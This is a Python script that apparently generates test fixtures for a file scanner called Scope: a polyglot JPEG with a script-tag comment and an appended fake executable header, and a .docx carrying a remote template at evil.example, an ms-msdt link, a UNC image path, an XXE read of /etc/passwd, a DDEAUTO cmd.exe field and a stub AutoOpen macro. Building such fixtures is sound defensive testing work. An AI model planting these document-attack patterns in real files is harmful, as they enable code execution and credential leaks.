"""Generate inert test fixtures for Scope: a docx with suspicious structure and a polyglot JPEG."""
import io, struct, sys, zipfile
from pathlib import Path
from PIL import Image

out = Path(sys.argv[1] if len(sys.argv) > 1 else ".")
out.mkdir(parents=True, exist_ok=True)

def jpeg(exif_comment=b"<script>alert(1)</script>", trailer=b""):
    buf = io.BytesIO()
    Image.new("RGB", (32, 32), (200, 40, 40)).save(buf, "JPEG")
    d = buf.getvalue()
    tiff = b"II*\x00\x08\x00\x00\x00" + struct.pack("<H", 2)
    tiff += struct.pack("<HHII", 0x010F, 2, 6, 38) + struct.pack("<HHII", 0x0131, 2, 5000, 0x7FFF0000)
    tiff += b"\x00\x00\x00\x00" + b"Evil\x00\x00"
    exif = b"Exif\x00\x00" + tiff
    app1 = b"\xff\xe1" + struct.pack(">H", len(exif) + 2) + exif
    com = b"\xff\xfe" + struct.pack(">H", len(exif_comment) + 2) + exif_comment
    return d[:2] + app1 + com + d[2:] + trailer

fake_pe = b"MZ" + b"\x90" * 58 + struct.pack("<I", 0x80) + b"\x00" * 64 + b"PE\x00\x00" + b"\x00" * 64
(out / "polyglot.jpg").write_bytes(jpeg(trailer=fake_pe))

png = io.BytesIO(); Image.new("RGB", (8, 8), (0, 90, 200)).save(png, "PNG")

ct = '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>'
rels = '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="ms-msdt:/id PCWDiagnostic" TargetMode="External"/><Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="file://\\\\10.0.0.5\\share\\a.png" TargetMode="External"/></Relationships>'
doc = '<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:instrText>DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"</w:instrText></w:r><w:r><w:t>Hello &x;</w:t></w:r></w:p></w:body></w:document>'
core = '<?xml version="1.0"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:creator>J. Doe</dc:creator><cp:lastModifiedBy>mallory</cp:lastModifiedBy></cp:coreProperties>'
with zipfile.ZipFile(out / "suspicious.docx", "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("[Content_Types].xml", ct)
    z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
    z.writestr("word/document.xml", doc)
    z.writestr("word/_rels/document.xml.rels", rels)
    z.writestr("docProps/core.xml", core)
    z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64 + b"_VBA_PROJECT\x00AutoOpen\x00CreateObject(\"WScript.Shell\")")
    z.writestr("word/media/image1.png", png.getvalue())
    z.writestr("word/media/image2.jpg", jpeg(trailer=fake_pe))
    z.writestr("word/media/logo.png", jpeg())  # content/extension mismatch
    z.writestr("word/embeddings/payload.bin", fake_pe)
print("wrote", *sorted(p.name for p in out.iterdir()))
